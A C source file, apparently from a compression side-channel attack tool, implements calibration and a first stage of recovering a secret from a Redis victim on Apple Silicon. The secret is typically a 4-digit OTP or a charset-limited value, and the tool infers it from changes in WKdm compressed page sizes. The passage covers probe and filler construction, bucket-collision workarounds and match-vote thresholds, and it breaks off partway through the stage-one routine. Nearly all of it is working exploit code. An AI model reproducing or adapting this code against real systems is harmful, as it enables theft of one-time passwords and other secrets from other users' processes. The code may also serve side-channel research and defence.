#include <assert.h>
#include <limits.h>
#include <string.h>

#include "attack_redis_oracle.h"
#include "solver.h"

#define STAGE1_BIT9_PASSES 2
#define STAGE1_PROGRESS_INTERVAL 100
#define STAGE1_MAX_GROUPS (1u << 18)
#define OTP_STAGE1_SLOT_COUNT 3

#define STAGE2_EXACT_SUFFIX 0x42u
#define STAGE2_LOWER_CANDIDATE_COUNT 512u
#define STAGE2_PROGRESS_INTERVAL 128
#define OTP_STAGE2_MIN_CLEAR_WIN_VOTES 6
#define OTP_STAGE2_MAX_SECOND_VOTES 2
#define OTP_STAGE2_MIN_WIN_GAP 3
#define OTP_STAGE2_RESCAN_RETRIES 16
#define FILLER_FLAT_RETRY_ATTEMPTS 3
#define FILLER_CONFIRM_RETRY_MULTIPLIER 2

enum {
  FIND_FILLER_FATAL = -1,
  FIND_FILLER_OK = 0,
  FIND_FILLER_RETRY_FLAT = 1,
  FIND_FILLER_RETRY_MEAS = 2,
};

/* Filler calibration shared by both stages. Measure chunks at T=CAL_DENSE_MIN,
 * then bsearch in [CAL_DENSE_MIN, CAL_MAX_TARGET] for the smallest T whose
 * compressed page crosses to the next 64-byte boundary. */
#define CAL_MAX_TARGET    650
#define CAL_DENSE_MIN     80
#define CAL_MAX_SAMPLES   256
#define CAL_DELTA_MAX     ATTACK_DELTA_MAX
#define CAL_DELTA_FLOOR   ATTACK_DELTA_FLOOR
#define CAL_MAX_FILLER    24
#define CAL_MAX_PROBE     16
#define CAL_SEND_LEN      (CAL_MAX_FILLER + CAL_MAX_PROBE)
_Static_assert(CAL_SEND_LEN == ATTACK_SEND_LEN, "CAL_SEND_LEN and ATTACK_SEND_LEN must match");

static inline int cal_n_retries(void) {
  const char *s = getenv("WKDM_CAL_RETRIES");
  int v = s ? atoi(s) : 16;
  if (v < 1) v = 1;
  if (v > CAL_MAX_SAMPLES) v = CAL_MAX_SAMPLES;
  return v;
}

static inline uint32_t make_stage1_probe(uint32_t upper22_shifted, int bit9) {
  return upper22_shifted
       | ((uint32_t)(bit9 != 0) << 9)
       | ATTACK_STAGE1_PROBE_LOW_BITS;
}

static inline int charset_mode(const attack_ctx_t *ctx) {
  return ctx && ctx->charset_len > 0;
}

static inline int stage1_candidate_is_poisoned(uint32_t upper22);

static uint32_t build_charset_groups(const attack_ctx_t *ctx,
                                     uint32_t *out, uint32_t max_n) {
  uint8_t *seen;
  uint32_t n = 0;

  if (!charset_mode(ctx) || !out || max_n == 0) return 0;

  seen = calloc(STAGE1_MAX_GROUPS, 1);
  if (!seen) return 0;

  /* The Stage-1 group is upper22>>4:
   *   group = (b1>>6) | (b2<<2) | (b3<<10).
   * Iterate b3,b2,b1 in user charset order so WKDM_STAGE1_MAX_GROUPS can
   * select a low-end prefix of the searched alphabet for quick validation. */
  for (int i3 = 0; i3 < ctx->charset_len; i3++) {
    uint32_t b3 = ctx->charset[i3];
    for (int i2 = 0; i2 < ctx->charset_len; i2++) {
      uint32_t b2 = ctx->charset[i2];
      for (int i1 = 0; i1 < ctx->charset_len; i1++) {
        uint32_t b1 = ctx->charset[i1];
        uint32_t group = (b1 >> 6) | (b2 << 2) | (b3 << 10);
        if (group >= STAGE1_MAX_GROUPS || seen[group]) continue;
        seen[group] = 1;
        if (n < max_n) out[n++] = group;
      }
    }
  }

  free(seen);
  return n;
}

static uint32_t build_charset_lower9s(const attack_ctx_t *ctx,
                                      uint32_t *out, uint32_t max_n) {
  uint8_t seen[STAGE2_LOWER_CANDIDATE_COUNT] = {0};
  uint32_t n = 0;

  if (!charset_mode(ctx) || !out || max_n == 0) return 0;

  /* lower9 = b0 | ((b1 & 1) << 8). Keep charset order so low-end secrets
   * appear early when Stage 2 early-exit is enabled. */
  for (int i1 = 0; i1 < ctx->charset_len; i1++) {
    uint32_t b1 = ctx->charset[i1];
    for (int i0 = 0; i0 < ctx->charset_len; i0++) {
      uint32_t b0 = ctx->charset[i0];
      uint32_t lower = b0 | ((b1 & 1u) << 8);
      if (lower >= STAGE2_LOWER_CANDIDATE_COUNT || seen[lower]) continue;
      seen[lower] = 1;
      if (n < max_n) out[n++] = lower;
    }
  }

  return n;
}

static int build_charset_stage1_group_candidates(const attack_ctx_t *ctx,
                                                 uint32_t *candidates,
                                                 uint8_t *slots,
                                                 uint32_t group,
                                                 int bit9) {
  uint8_t seen_slots[ATTACK_MULTI_K] = {0};
  uint32_t group_b1_hi = group & 0x3u;
  int out = 0;

  if (!charset_mode(ctx)) return 0;

  for (int i = 0; i < ctx->charset_len; i++) {
    uint32_t b1 = ctx->charset[i];
    if ((b1 >> 6) != group_b1_hi) continue;

    uint8_t slot = (uint8_t)((b1 >> 2) & 0xFu);
    if (seen_slots[slot]) continue;
    seen_slots[slot] = 1;

    uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
    if (stage1_candidate_is_poisoned(upper22)) continue;

    candidates[out] = make_stage1_probe(upper22 << 10, bit9);
    if (slots) slots[out] = slot;
    out++;
  }

  return out;
}

/* OTP mode is sensitive to one-off early vote leads across 100 groups.
 * Reconfirm provisional Stage 1 matches using the full retry budget and
 * require a modest absolute match-vote floor. */
static inline int otp_stage1_min_match_votes(int retries, int decision_margin) {
  int required_lead = decision_margin + (decision_margin == 0);
  /* Scale the confirm gate with retries instead of pinning at 8: with
   * fewer retries (12) the 40% threshold matches the per-retry hit rate
   * the dirty-delta filter produces for a true match, while keeping the
   * gate well above noise (typically 0-3/retries on non-true groups). */
  int default_min = (retries * 2 + 4) / 5;  /* ~40%, rounded */
  if (default_min < 3) default_min = 3;
  if (default_min > retries) default_min = retries;
  if (default_min < required_lead) default_min = required_lead;
  return env_get_int("WKDM_OTP_STAGE1_MIN_MATCH_VOTES",
                     default_min, required_lead, retries);
}

static inline int otp_stage2_has_clear_winner(int best_votes, int second_best_votes) {
  return best_votes >= OTP_STAGE2_MIN_CLEAR_WIN_VOTES &&
         second_best_votes <= OTP_STAGE2_MAX_SECOND_VOTES &&
         (best_votes - second_best_votes) >= OTP_STAGE2_MIN_WIN_GAP;
}

/* Redis bin-224 SDS header bytes 0xC0 0xDC 0x01 (len=192, alloc=220,
 * SDS_TYPE_8 flag=1) combine with the first value byte (usually zero)
 * into the word 0x0001DCC0, which appears once per SDS slot (~73 times
 * per 16 KB chunk). On Apple Silicon wk_hw_bucket(0x0001DCC0) = 0, so
 * dict[0] is permanently populated with this word. Any Stage 1 candidate
 * whose upper22 also hashes to bucket 0 either partial-matches (same
 * upper22 = 0x77) or overwrites dict[0] and disturbs the encoding of
 * every subsequent SDS header word in the C_SEG. Both cases produce
 * spurious MATCH votes in classify_prefix. We skip those slots entirely. */
#define WKDM_STAGE1_POISONED_BUCKET 0

/* Substitute bucket for the MISS dummy that replaces a poisoned Stage 1
 * slot in OTP mode. Bucket 3 is not reachable by any 4-ASCII-digit secret
 * (ASCII OTP byte0 values hash to buckets {0,1,2,4,5,6,8,9,A,C,D,E}),
 * not the OTP filler bucket (7), and not the SDS-header-poisoned bucket
 * (0). Keeping the dummy in a safe bucket preserves classify_prefix's
 * fixed 3-word template across every OTP group so calibration and scan
 * see identical candidate counts; variable-width groups otherwise cause
 * a systematic compressed-size delta that mimics a true MATCH on every
 * b2 in {'3','7'} group. */
#define WKDM_STAGE1_OTP_DUMMY_BUCKET 3

static inline int stage1_candidate_is_poisoned(uint32_t upper22) {
  return (int)wk_hw_bucket(upper22 << 10) == WKDM_STAGE1_POISONED_BUCKET;
}

static inline uint32_t make_stage1_dummy(uint32_t bucket, int bit9);

static int build_stage1_group_candidates(const attack_ctx_t *ctx,
                                         uint32_t *candidates, uint8_t *slots,
                                         uint32_t group, int bit9) {
  int out = 0;
  if (ctx->numeric_otp) {
    static const uint8_t otp_slots[OTP_STAGE1_SLOT_COUNT] = {12, 13, 14};
    for (int i = 0; i < OTP_STAGE1_SLOT_COUNT; i++) {
      uint8_t slot = otp_slots[i];
      uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
      if (stage1_candidate_is_poisoned(upper22)) {
        candidates[out] = make_stage1_dummy(WKDM_STAGE1_OTP_DUMMY_BUCKET, bit9);
      } else {
        candidates[out] = make_stage1_probe(upper22 << 10, bit9);
      }
      if (slots) slots[out] = slot;
      out++;
    }
    return out;
  }
  if (charset_mode(ctx)) {
    return build_charset_stage1_group_candidates(ctx, candidates, slots, group, bit9);
  }

  for (int slot = 0; slot < ATTACK_MULTI_K; slot++) {
    uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
    if (stage1_candidate_is_poisoned(upper22)) continue;
    candidates[out] = make_stage1_probe(upper22 << 10, bit9);
    if (slots) slots[out] = (uint8_t)slot;
    out++;
  }
  return out;
}

/* MISS-class dummy hashing to `bucket`. Same bit-length as a candidate, so
 * swapping candidates<->dummies preserves T and keeps the group cal valid.
 * upper22 bottom byte tuned so ((u22>>4)^(u22&0xF))&0xF == bucket; top 14
 * bits fixed outside any realistic page content. */
static inline uint32_t make_stage1_dummy(uint32_t bucket, int bit9) {
  uint32_t lo8 = 0xA0u | ((0xAu ^ (bucket & 0xFu)) & 0xFu);
  uint32_t upper22_shifted = ((0x3FFF00u | lo8) << 10);
  return upper22_shifted
       | ((uint32_t)(bit9 != 0) << 9)
       | ATTACK_STAGE1_PROBE_LOW_BITS;
}

static int build_stage1_calibration_probe(const attack_ctx_t *ctx,
                                          uint32_t *probe,
                                          uint32_t group,
                                          int bit9,
                                          int use_dummies) {
  uint8_t slots[ATTACK_MULTI_K];
  int n = build_stage1_group_candidates(ctx, probe, slots, group, bit9);
  (void)slots;

  if (!use_dummies) return n;

  for (int i = 0; i < n; i++) {
    probe[i] = make_stage1_dummy(wk_hw_bucket(probe[i]), bit9);
  }
  return n;
}

static inline int delta_is_clean(int64_t delta) {
  return delta > CAL_DELTA_FLOOR && delta < CAL_DELTA_MAX;
}

/* Nearest decomposable target to `mid` in (lo, hi), stepping +/-2 up to +/-18. */
static int find_feasible_near(int mid, int lo, int hi) {
  for (int step = 0; step <= 18; step += 2) {
    for (int sign = 1; sign >= -1; sign -= 2) {
      int test = mid + sign * step;
      packet_counts_t tc;
      if (test > lo && test < hi && prefix_decompose(test, &tc)) return test;
      if (step == 0) break;  /* +/-0 is the same point */
    }
  }
  return -1;
}

/* Measure the probe page's compressed chunk count. Runs CAL_N_RETRIES
 * send_and_measure calls, keeps deltas in [FLOOR, MAX], returns the
 * median (probe-chunk events dominate; outliers are pressure batch noise). */
static size_t cal_measure_chunks_with_retries(const attack_ctx_t *ctx,
                                              const uint32_t *send_buf,
                                              int n_retries) {
  if (n_retries < 1) n_retries = 1;
  if (n_retries > CAL_MAX_SAMPLES) n_retries = CAL_MAX_SAMPLES;
  int64_t samples_v[CAL_MAX_SAMPLES];
  int samples = 0;
  for (int i = 0; i < n_retries; i++) {
    int64_t d = send_and_measure(ctx, send_buf, CAL_SEND_LEN);
    if (!delta_is_clean(d)) continue;
    samples_v[samples++] = d;
  }
  if (samples == 0) return 0;
  for (int i = 1; i < samples; i++) {
    int64_t v = samples_v[i]; int j = i - 1;
    while (j >= 0 && samples_v[j] > v) { samples_v[j+1] = samples_v[j]; j--; }
    samples_v[j+1] = v;
  }
  int64_t median = samples_v[samples / 2];
  return ((uint64_t)median + 63u) / 64u;
}

static inline size_t cal_measure_chunks(const attack_ctx_t *ctx, const uint32_t *send_buf) {
  return cal_measure_chunks_with_retries(ctx, send_buf, cal_n_retries());
}

static inline int cal_confirm_retries(void) {
  int base = cal_n_retries();
  if (base > CAL_MAX_SAMPLES / FILLER_CONFIRM_RETRY_MULTIPLIER) return CAL_MAX_SAMPLES;
  return base * FILLER_CONFIRM_RETRY_MULTIPLIER;
}

/* Build the same fixed-width [zero pad | filler(target) | probe] buffer
 * used by classification and measure its compressed chunks. Returns 0 on
 * infeasible target or measurement failure. */
static size_t measure_target_chunks(const attack_ctx_t *ctx, int target,
                                    int bucket, int filler_bit9,
                                    const uint32_t *probe, int probe_len) {
  packet_counts_t counts;
  if (!prefix_decompose(target, &counts)) return 0;
  uint32_t filler_words[CAL_MAX_FILLER] = {0};
  uint32_t send_buf[CAL_SEND_LEN];
  int flen = build_prefix_filler(&counts, bucket, filler_bit9, filler_words);
  build_oracle_send_buf(send_buf, filler_words, flen, probe, probe_len);
  return cal_measure_chunks(ctx, send_buf);
}

/* Binary-search smallest feasible T where chunks > threshold. */
static int cal_bsearch(const attack_ctx_t *ctx, int bucket, int filler_bit9,
                      const uint32_t *probe, int probe_len, size_t threshold,
                      int lo_target, int hi_target, int *queries) {
  int lo = lo_target, hi = hi_target;
  while (hi - lo > 2) {
    int mid = ((lo + hi) / 2) & ~1;
    int target = find_feasible_near(mid, lo, hi);
    if (target < 0) { lo = mid; continue; }

    (*queries)++;
    size_t chunks = measure_target_chunks(ctx, target, bucket, filler_bit9, probe, probe_len);
    if (chunks == 0) { lo = mid; continue; }
    if (chunks > threshold) hi = target;
    else lo = target;
  }
  return hi;
}

static int find_filler_once(const attack_ctx_t *ctx,
                            const uint32_t *probe, int probe_len,
                            int bucket, int filler_bit9,
                            uint32_t *filler_out, calibration_t *cal,
                            size_t *chunks_floor_out, size_t *chunks_hi_out,
                            int *confirmed_out) {
  memset(cal, 0, sizeof(*cal));
  assert(probe_len <= CAL_MAX_PROBE);

  int queries = 2;

  /* Anchor endpoints; require a transition between them. */
  size_t chunks_floor = measure_target_chunks(ctx, CAL_DENSE_MIN, bucket, filler_bit9, probe, probe_len);
  size_t chunks_max   = measure_target_chunks(ctx, CAL_MAX_TARGET, bucket, filler_bit9, probe, probe_len);
  if (getenv("WKDM_SWEEP")) {
    fprintf(stderr, "  [sweep] T=%d chunks=%zu\n", CAL_DENSE_MIN, chunks_floor);
    for (int t = CAL_DENSE_MIN + 2; t < CAL_MAX_TARGET; t += 2) {
      packet_counts_t tc;
      if (!prefix_decompose(t, &tc)) continue;
      size_t c = measure_target_chunks(ctx, t, bucket, filler_bit9, probe, probe_len);
      if (c > 0) fprintf(stderr, "  [sweep] T=%d chunks=%zu (M=%d P=%d E=%d Z=%d)\n",
                         t, c, tc.miss, tc.partial, tc.exact, tc.zero);
    }
    fprintf(stderr, "  [sweep] T=%d chunks=%zu\n", CAL_MAX_TARGET, chunks_max);
  }
  if (chunks_floor == 0 || chunks_max == 0) {
    LOG_WARN("find_filler: endpoint measurement failed in [%d, %d] (floor=%zu, max=%zu)\n",
             CAL_DENSE_MIN, CAL_MAX_TARGET, chunks_floor, chunks_max);
    return FIND_FILLER_RETRY_MEAS;
  }
  if (chunks_max <= chunks_floor) {
    LOG_WARN("find_filler: no transition in [%d, %d] (floor=%zu, max=%zu)\n",
             CAL_DENSE_MIN, CAL_MAX_TARGET, chunks_floor, chunks_max);
    return FIND_FILLER_RETRY_FLAT;
  }
  LOG_INFO("find_filler: chunks_floor(T=%d)=%zu\n", CAL_DENSE_MIN, chunks_floor);

  int hi = cal_bsearch(ctx, bucket, filler_bit9, probe, probe_len, chunks_floor,
                       CAL_DENSE_MIN, CAL_MAX_TARGET, &queries);
  if (hi < 0) return FIND_FILLER_FATAL;

  /* WKDM_FORCE_T=<bits>: override the bsearch-picked T. */
  if (getenv("WKDM_FORCE_T")) {
    int forced = atoi(getenv("WKDM_FORCE_T"));
    packet_counts_t tc;
    if (prefix_decompose(forced, &tc)) {
      LOG_WARN("find_filler: overriding hi=%d -> forced=%d\n", hi, forced);
      hi = forced;
    }
  }

  packet_counts_t counts;
  if (!prefix_decompose(hi, &counts)) {
    LOG_WARN("find_filler: hi=%d not decomposable\n", hi);
    return FIND_FILLER_FATAL;
  }
  int flen = build_prefix_filler(&counts, bucket, filler_bit9, filler_out);

  uint32_t send_buf[CAL_SEND_LEN];
  build_oracle_send_buf(send_buf, filler_out, flen, probe, probe_len);
  int confirm_retries = cal_confirm_retries();
  size_t chunks_hi = cal_measure_chunks_with_retries(ctx, send_buf, confirm_retries);
  queries++;
  if (chunks_hi == 0) {
    LOG_WARN("find_filler: chunks_hi measurement failed at hi=%d\n", hi);
    return FIND_FILLER_RETRY_MEAS;
  }

  cal->counts        = counts;
  cal->hi            = hi;
  /* Anchor at the floor so a noisy chunks_hi cannot shift both anchors up. */
  cal->match_delta   = (int)(chunks_floor * 64);
  cal->nomatch_delta = (int)((chunks_floor + 1) * 64);
  cal->bucket        = bucket;
  if (chunks_floor_out) *chunks_floor_out = chunks_floor;
  if (chunks_hi_out) *chunks_hi_out = chunks_hi;
  if (confirmed_out) *confirmed_out = (chunks_hi == chunks_floor + 1);
  LOG_INFO("find_filler: hi=%d M=%d P=%d E=%d Z=%d bucket=%d bit9=%d (%d words, %d queries, confirm_retries=%d) floor=%zu hi_chunks=%zu match=%d nomatch=%d status=%s\n",
           hi, counts.miss, counts.partial, counts.exact, counts.zero,
           bucket, filler_bit9, flen, queries, confirm_retries,
           chunks_floor, chunks_hi, cal->match_delta, cal->nomatch_delta,
           chunks_hi == chunks_floor + 1 ? "transition" : "flat");
  return FIND_FILLER_OK;
}

static void remember_best_filler(int bucket,
                                 const calibration_t *candidate_cal,
                                 const uint32_t *candidate_filler,
                                 size_t candidate_chunks_hi,
                                 int candidate_confirmed,
                                 int *best_valid,
                                 int *best_confirmed,
                                 int *best_bucket,
                                 calibration_t *best_cal,
                                 uint32_t *best_filler,
                                 size_t *best_chunks_hi) {
  if (!best_valid || !best_confirmed || !best_bucket || !best_cal || !best_filler || !best_chunks_hi) return;

  if (!*best_valid ||
      candidate_cal->hi > best_cal->hi ||
      (candidate_cal->hi == best_cal->hi && candidate_chunks_hi > *best_chunks_hi) ||
      (candidate_cal->hi == best_cal->hi && candidate_chunks_hi == *best_chunks_hi &&
       candidate_confirmed && !*best_confirmed)) {
    *best_valid = 1;
    *best_confirmed = candidate_confirmed;
    *best_bucket = bucket;
    *best_cal = *candidate_cal;
    *best_chunks_hi = candidate_chunks_hi;
    memcpy(best_filler, candidate_filler, CAL_MAX_FILLER * sizeof(uint32_t));
  }
}

static int find_filler_try_bucket(const attack_ctx_t *ctx,
                                  const uint32_t *probe, int probe_len,
                                  int bucket, int filler_bit9,
                                  uint32_t *filler_out, calibration_t *cal,
                                  int *best_valid,
                                  int *best_confirmed,
                                  int *best_bucket,
                                  calibration_t *best_cal,
                                  uint32_t *best_filler,
                                  size_t *best_chunks_hi) {
  int retry_state = FIND_FILLER_RETRY_MEAS;
  for (int attempt = 1; attempt <= FILLER_FLAT_RETRY_ATTEMPTS; attempt++) {
    uint32_t candidate_filler[CAL_MAX_FILLER] = {0};
    calibration_t candidate_cal;
    size_t chunks_floor = 0;
    size_t chunks_hi = 0;
    int confirmed = 0;

    int rc = find_filler_once(ctx, probe, probe_len, bucket, filler_bit9,
                              candidate_filler, &candidate_cal,
                              &chunks_floor, &chunks_hi, &confirmed);
    if (rc < 0) return FIND_FILLER_FATAL;
    if (rc == FIND_FILLER_RETRY_MEAS || rc == FIND_FILLER_RETRY_FLAT) {
      retry_state = rc;
      continue;
    }

    remember_best_filler(bucket, &candidate_cal, candidate_filler,
                         chunks_hi, confirmed,
                         best_valid, best_confirmed, best_bucket,
                         best_cal, best_filler, best_chunks_hi);

    if (confirmed) {
      *cal = candidate_cal;
      memcpy(filler_out, candidate_filler, CAL_MAX_FILLER * sizeof(uint32_t));
      if (attempt > 1) {
        LOG_INFO("find_filler: accepted bucket=%d after %d attempts\n", bucket, attempt);
      }
      return FIND_FILLER_OK;
    }

    if (attempt < FILLER_FLAT_RETRY_ATTEMPTS) {
      LOG_WARN("find_filler: flat hi=%d bucket=%d attempt %d/%d (hi_chunks=%zu floor=%zu); retrying same bucket\n",
               candidate_cal.hi, bucket, attempt, FILLER_FLAT_RETRY_ATTEMPTS,
               chunks_hi, chunks_floor);
    }
    retry_state = FIND_FILLER_RETRY_FLAT;
  }

  return (best_valid && *best_valid) ? FIND_FILLER_RETRY_FLAT : retry_state;
}

/* Calibrate a filler so [filler | probe] lands just past a 64-byte boundary.
 * A MATCH (probe word encodes as PARTIAL/EXACT instead of MISS) shifts delta
 * down by one chunk. filler_bit9 must differ from probe bit9 to avoid
 * same-bucket collisions. */
static int find_filler(const attack_ctx_t *ctx,
                       const uint32_t *probe, int probe_len,
                       int bucket, int filler_bit9,
                       uint32_t *filler_out, calibration_t *cal) {
  static const int otp_bucket_rotation_list[] = {7, 6, 5, 4, 2, 1, 8, 9, 10, 11};
  int best_valid = 0;
  int best_confirmed = 0;
  int best_bucket = bucket;
  calibration_t best_cal = {0};
  uint32_t best_filler[CAL_MAX_FILLER] = {0};
  size_t best_chunks_hi = 0;

  int rc = find_filler_try_bucket(ctx, probe, probe_len, bucket, filler_bit9,
                                  filler_out, cal,
                                  &best_valid, &best_confirmed, &best_bucket,
                                  &best_cal, best_filler, &best_chunks_hi);
  if (rc == FIND_FILLER_OK) return FIND_FILLER_OK;

  if (ctx->numeric_otp) {
    if (rc == FIND_FILLER_RETRY_FLAT) {
      LOG_WARN("find_filler: bucket=%d stayed flat after %d attempts; rotating filler bucket\n",
               bucket, FILLER_FLAT_RETRY_ATTEMPTS);
    } else if (rc == FIND_FILLER_RETRY_MEAS) {
      LOG_WARN("find_filler: bucket=%d had only endpoint measurement failures after %d attempts; rotating filler bucket\n",
               bucket, FILLER_FLAT_RETRY_ATTEMPTS);
    }

    for (size_t i = 0; i < sizeof(otp_bucket_rotation_list) / sizeof(otp_bucket_rotation_list[0]); i++) {
      int rotated_bucket = otp_bucket_rotation_list[i];
      if (rotated_bucket == bucket) continue;

      rc = find_filler_try_bucket(ctx, probe, probe_len, rotated_bucket, filler_bit9,
                                  filler_out, cal,
                                  &best_valid, &best_confirmed, &best_bucket,
                                  &best_cal, best_filler, &best_chunks_hi);
      if (rc == FIND_FILLER_OK) return FIND_FILLER_OK;
      if (rc == FIND_FILLER_RETRY_FLAT) {
        LOG_WARN("find_filler: rotated bucket=%d stayed flat after %d attempts\n",
                 rotated_bucket, FILLER_FLAT_RETRY_ATTEMPTS);
      }
    }
  }

  if (best_valid) {
    *cal = best_cal;
    memcpy(filler_out, best_filler, CAL_MAX_FILLER * sizeof(uint32_t));
    LOG_WARN("find_filler: falling back to best hi=%d bucket=%d without confirmed transition\n",
             best_cal.hi, best_bucket);
    return FIND_FILLER_OK;
  }

  LOG_WARN("find_filler: no valid hi across attempted filler buckets\n");
  return -1;
}

int stage1_calibration_probe(const attack_ctx_t* ctx, calibration_t* cal_out) {
  uint32_t group_list[8192];
  uint32_t cal_group = 0;
  uint32_t group_count = 0;
  int filler_bucket_s1 = ctx->numeric_otp ? 7 : 0;

  if (!ctx->numeric_otp && charset_mode(ctx)) {
    filler_bucket_s1 = env_get_int("WKDM_STAGE1_FILLER_BUCKET", 7, 0, 15);
  }

  if (ctx->numeric_otp) {
    int n = numeric_otp_groups(group_list, 8192);
    if (n <= 0) return -1;
    group_count = (uint32_t)n;
  } else if (charset_mode(ctx)) {
    uint32_t n = build_charset_groups(ctx, group_list, 8192);
    if (n == 0) return -1;
    group_count = n;
  }

  if (group_count > 0) {
    int group_offset = env_get_int("WKDM_STAGE1_GROUP_OFFSET", 0, 0, (int)STAGE1_MAX_GROUPS);
    int cal_group_offset = env_get_int("WKDM_STAGE1_CAL_GROUP_OFFSET",
                                       group_offset, 0, (int)STAGE1_MAX_GROUPS);
    if ((uint32_t)cal_group_offset >= group_count) {
      LOG_ERROR("Stage 1 calibration group offset %d exceeds group_count %u\n",
                cal_group_offset, group_count);
      return -1;
    }
    cal_group = group_list[cal_group_offset];
    if (cal_group_offset > 0 || cal_group_offset != group_offset) {
      LOG_INFO("Stage 1 calibration group offset=%d scan_offset=%d group=0x%X\n",
               cal_group_offset, group_offset, cal_group);
    }
  }

  /* Pin filler to the empirically-stable comp for OTP mode. Across many
   * trials, find_filler converges on M=3 P=0 E=1 Z=4 in bucket 7 with
   * hi=116 (chunks_floor=4, chunks_hi=5, match_delta=256, nomatch_delta=320)
   * whenever the page state is clean. Other comps it picks (M=14 P=2,
   * M=6 E=2 Z=4, etc.) consistently produce zero Stage 1 matches. Skip
   * the bsearch entirely and use the canned anchors. */
  int pin_filler = (ctx->numeric_otp || charset_mode(ctx)) &&
                   env_get_int("WKDM_PIN_OTP_FILLER", 0, 0, 1);
  if (pin_filler) {
    memset(cal_out, 0, sizeof(*cal_out));
    cal_out->counts.miss = 3;
    cal_out->counts.partial = 0;
    cal_out->counts.exact = 1;
    cal_out->counts.zero = 4;
    cal_out->hi = 116;
    cal_out->match_delta = 256;
    cal_out->nomatch_delta = 320;
    cal_out->bucket = filler_bucket_s1;
    LOG_INFO("find_filler: PINNED M=3 P=0 E=1 Z=4 bucket=%d hi=116 match=256 nomatch=320 (8 words)\n",
             filler_bucket_s1);
    return 0;
  }

  uint32_t dummy[CAL_MAX_FILLER];
  uint32_t group_probe[ATTACK_MULTI_K];
  int use_cal_dummies = env_get_int("WKDM_STAGE1_CAL_DUMMY", 0, 0, 1);
  int group_probe_len = build_stage1_calibration_probe(ctx, group_probe, cal_group,
                                                       /*bit9=*/0, use_cal_dummies);
  if (use_cal_dummies) {
    LOG_INFO("Stage 1 calibration uses guaranteed-nomatch dummy probe group=0x%X len=%d\n",
             cal_group, group_probe_len);
  }
  return find_filler(ctx, group_probe, group_probe_len, filler_bucket_s1, /*filler_bit9=*/0,
                     dummy, cal_out);
}

/* Stage 1: recover upper-23 bits of the victim word. Two passes (bit9=0, 1).
 * Default mode tests 16-slot groups. Numeric-OTP mode tests only slots
 * {12,13,14}, because ASCII digit b1 implies (b1 >> 2) is in that set. */
int run_stage1(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t scan_lo_upper22,
               uint32_t scan_hi_upper22, const calibration_t* cal_in, stage1_result_t* result) {
  memset(result, 0, sizeof(*result));
  result->recovered_bit9 = -1;

  uint64_t stage1_start = now_ns();
  uint64_t cal_ns = 0;
  int groups_tested = 0;

  /* Build the list of groups to test. Default = the linear range
   * [scan_lo, scan_hi]. With ctx->numeric_otp = 1, restrict to the 100
   * groups whose upper22 bits can result from a 4-byte ASCII-digit secret.
   * With ctx->charset_len > 0, restrict to groups reachable from that 4-byte
   * alphabet. */
  uint32_t *group_list = calloc(STAGE1_MAX_GROUPS, sizeof(*group_list));
  uint32_t group_count = 0;
  int stage1_slot_count = ctx->numeric_otp ? OTP_STAGE1_SLOT_COUNT : ATTACK_MULTI_K;
  if (!group_list) {
    LOG_ERROR("Stage 1 group-list allocation failed\n");
    return -1;
  }
  if (ctx->numeric_otp) {
    int n = numeric_otp_groups(group_list, 8192);
    group_count = (uint32_t)n;
    LOG_INFO("Stage 1 NUMERIC-OTP mode: %u groups, ~%u candidates\n",
             group_count, group_count * (uint32_t)stage1_slot_count * STAGE1_BIT9_PASSES);
  } else if (charset_mode(ctx)) {
    group_count = build_charset_groups(ctx, group_list, STAGE1_MAX_GROUPS);
    LOG_INFO("Stage 1 CHARSET mode: charset_len=%d groups=%u, ~%u candidates before caps\n",
             ctx->charset_len, group_count,
             group_count * (uint32_t)stage1_slot_count * STAGE1_BIT9_PASSES);
  } else {
    uint32_t group_lo = scan_lo_upper22 / ATTACK_MULTI_K;
    uint32_t group_hi = scan_hi_upper22 / ATTACK_MULTI_K + 1;
    group_count = group_hi - group_lo;
    if (group_count > 8192) {
      LOG_ERROR("Stage 1 group_count %u exceeds buffer 8192; narrow scan range\n", group_count);
      free(group_list);
      return -1;
    }
    for (uint32_t i = 0; i < group_count; i++) group_list[i] = group_lo + i;
    LOG_INFO("Stage 1 group range: %u..%u (%u groups, ~%u candidates)\n",
             group_lo, group_lo + group_count, group_count,
             group_count * (uint32_t)stage1_slot_count * STAGE1_BIT9_PASSES);
  }
  if (group_count == 0) {
    LOG_ERROR("Stage 1 group list is empty\n");
    free(group_list);
    return -1;
  }
  {
    int group_offset = env_get_int("WKDM_STAGE1_GROUP_OFFSET", 0, 0, (int)STAGE1_MAX_GROUPS);
    int max_groups = env_get_int("WKDM_STAGE1_MAX_GROUPS", 0, 0, (int)STAGE1_MAX_GROUPS);
    uint32_t original_group_count = group_count;
    if (group_offset > 0) {
      if ((uint32_t)group_offset >= group_count) {
        LOG_ERROR("Stage 1 group offset %d exceeds group_count %u\n",
                  group_offset, group_count);
        free(group_list);
        return -1;
      }
      memmove(group_list, group_list + group_offset,
              (size_t)(group_count - (uint32_t)group_offset) * sizeof(*group_list));
      group_count -= (uint32_t)group_offset;
    }
    if (max_groups > 0 && (uint32_t)max_groups < group_count) {
      group_count = (uint32_t)max_groups;
    }
    if (group_offset > 0 || max_groups > 0) {
      LOG_INFO("Stage 1 group window: offset=%d max=%d selected=%u/%u groups\n",
               group_offset, max_groups, group_count, original_group_count);
    }
  }

  /* Filler bucket: in default mode we use 0; in numeric-OTP mode we
   * start with bucket 7, which no ASCII-digit secret can hash to (ASCII
   * OTPs occupy {0,1,2,4,5,6,8,9,10,12,13,14}). Avoiding the secret's
   * bucket keeps the filler from overwriting dict[secret.bucket] before
   * the matching candidate is encoded. Bucket 3 is reserved for spray-
   * SDS headers so we avoid that too. In OTP mode find_filler() may
   * rotate off bucket 7 if calibration can't find a clean transition
   * there; the actual bucket used is read from group_cal.bucket below
   * so the scan filler matches the calibrated anchors. */
  calibration_t group_cal;
  if (cal_in) {
    /* Reuse the candidate calibration; retries pass NULL and recalibrate. */
    group_cal = *cal_in;
  } else {
    uint64_t cal_start = now_ns();
    int rc = stage1_calibration_probe(ctx, &group_cal);
    cal_ns += now_ns() - cal_start;
    if (rc < 0) {
      LOG_ERROR("group filler calibration failed\n");
      free(group_list);
      return -1;
    }
  }
  int filler_bucket_s1 = group_cal.bucket;
  LOG_INFO("Stage 1 scan filler bucket=%d (from calibration)\n", filler_bucket_s1);

  int otp_min_match_votes = 0;
